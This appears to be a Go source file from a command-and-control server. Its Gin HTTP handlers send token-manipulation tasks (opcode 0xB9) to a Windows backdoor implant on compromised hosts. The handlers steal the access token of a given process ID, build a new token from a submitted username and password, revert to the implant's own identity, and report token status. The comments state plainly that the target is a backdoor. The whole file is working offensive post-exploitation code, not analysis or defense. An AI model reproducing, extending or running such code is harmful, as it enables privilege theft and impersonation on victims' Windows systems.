package api

import (
	"context"
	"encoding/base64"
	"strconv"
	"strings"
	"time"

	"github.com/gin-gonic/gin"

	"xuantong/pkg/model"
	pb "xuantong/sdk/proto"
)

// 令牌操纵（0xB9）的 master 编排：仅 Windows 后门（caps 含 token_ops_v1）。
// 内容为子动作 steal|<pid> / make|<b64(user)>|<b64(pass)>|<logontype> /
// revert / status；make 的口令 base64 后拼装，落库与展示走脱敏表。

// tokenHostPreflight 校验主机在线、Windows、caps 含 token_ops_v1。
func (h *Handler) tokenHostPreflight(c *gin.Context, hostID string) (string, int, string) {
	host := strings.TrimSpace(hostID)
	if host == "" {
		return "", 400, "请指定主机"
	}
	ctx, cancel := context.WithTimeout(c.Request.Context(), 10*time.Second)
	defer cancel()
	var info *pb.HostInfoMsg
	if err := h.callHost(ctx, host, func(client pb.ListenerWorkerServiceClient) error {
		var err error
		info, err = client.GetHostInfo(ctx, &pb.HostIdReq{HostId: host})
		return err
	}); err != nil || info == nil {
		return "", 500, "查询主机信息错误"
	}
	if !info.GetOnline() {
		return "", 400, "主机不在线"
	}
	if !strings.EqualFold(info.GetOsType(), "windows") {
		return "", 400, "令牌操纵仅支持 Windows 主机"
	}
	if !strings.Contains(info.GetCaps(), "token_ops_v1") {
		return "", 400, "主机未声明 token_ops_v1，需重新编译部署后门"
	}
	return host, 0, ""
}

// TokenSteal 下发 0xB9 steal：<pid>。
func (h *Handler) TokenSteal(c *gin.Context) {
	var params struct {
		ID  string `json:"id"`
		PID int    `json:"pid"`
	}
	_ = c.ShouldBindJSON(&params)
	host, code, msg := h.tokenHostPreflight(c, params.ID)
	if code != 0 {
		failJSON(c, code, msg)
		return
	}
	if params.PID <= 0 {
		failJSON(c, 400, "PID 非法")
		return
	}
	pidStr := strconv.Itoa(params.PID)
	ok, sendMsg, _ := h.sendTaskEx(host, "0xB9", "steal|"+pidStr, h.currentUser(c))
	h.audit(c, model.AuditActionTokenSteal, "host", host, pidStr,
		"窃取 PID "+pidStr+" 的令牌", ok, sendMsg)
	if !ok {
		failJSON(c, 400, sendMsg)
		return
	}
	okJSON(c, "令牌窃取任务已下发")
}

// TokenMake 下发 0xB9 make：<b64(user)>|<b64(pass)>|<logontype>。
func (h *Handler) TokenMake(c *gin.Context) {
	var params struct {
		ID        string `json:"id"`
		Username  string `json:"username"`
		Password  string `json:"password"`
		LogonType string `json:"logon_type"` // 空=netonly / interactive
	}
	_ = c.ShouldBindJSON(&params)
	host, code, msg := h.tokenHostPreflight(c, params.ID)
	if code != 0 {
		failJSON(c, code, msg)
		return
	}
	if strings.TrimSpace(params.Username) == "" || params.Password == "" {
		failJSON(c, 400, "请填写用户名与口令")
		return
	}
	if strings.ContainsAny(params.Username, "|") {
		failJSON(c, 400, "用户名含非法字符")
		return
	}
	switch params.LogonType {
	case "", "netonly", "interactive":
	default:
		failJSON(c, 400, "登录类型必须是 netonly 或 interactive")
		return
	}
	content := "make|" + base64.StdEncoding.EncodeToString([]byte(params.Username)) + "|" +
		base64.StdEncoding.EncodeToString([]byte(params.Password)) + "|" + params.LogonType
	ok, sendMsg, _ := h.sendTaskEx(host, "0xB9", content, h.currentUser(c))
	logon := params.LogonType
	if logon == "" {
		logon = "netonly"
	}
	h.audit(c, model.AuditActionTokenMake, "host", host, params.Username,
		"铸造令牌 "+params.Username+"（"+logon+"）", ok, sendMsg)
	if !ok {
		failJSON(c, 400, sendMsg)
		return
	}
	okJSON(c, "令牌铸造任务已下发")
}

// TokenRevert 下发 0xB9 revert。
func (h *Handler) TokenRevert(c *gin.Context) {
	var params struct {
		ID string `json:"id"`
	}
	_ = c.ShouldBindJSON(&params)
	host, code, msg := h.tokenHostPreflight(c, params.ID)
	if code != 0 {
		failJSON(c, code, msg)
		return
	}
	ok, sendMsg, _ := h.sendTaskEx(host, "0xB9", "revert", h.currentUser(c))
	h.audit(c, model.AuditActionTokenRevert, "host", host, "", "恢复进程自身身份", ok, sendMsg)
	if !ok {
		failJSON(c, 400, sendMsg)
		return
	}
	okJSON(c, "恢复身份任务已下发")
}

// TokenStatus 下发 0xB9 status。
func (h *Handler) TokenStatus(c *gin.Context) {
	var params struct {
		ID string `json:"id"`
	}
	_ = c.ShouldBindJSON(&params)
	host, code, msg := h.tokenHostPreflight(c, params.ID)
	if code != 0 {
		failJSON(c, code, msg)
		return
	}
	ok, sendMsg, _ := h.sendTaskEx(host, "0xB9", "status", h.currentUser(c))
	if !ok {
		failJSON(c, 400, sendMsg)
		return
	}
	okJSON(c, "身份查询任务已下发")
}
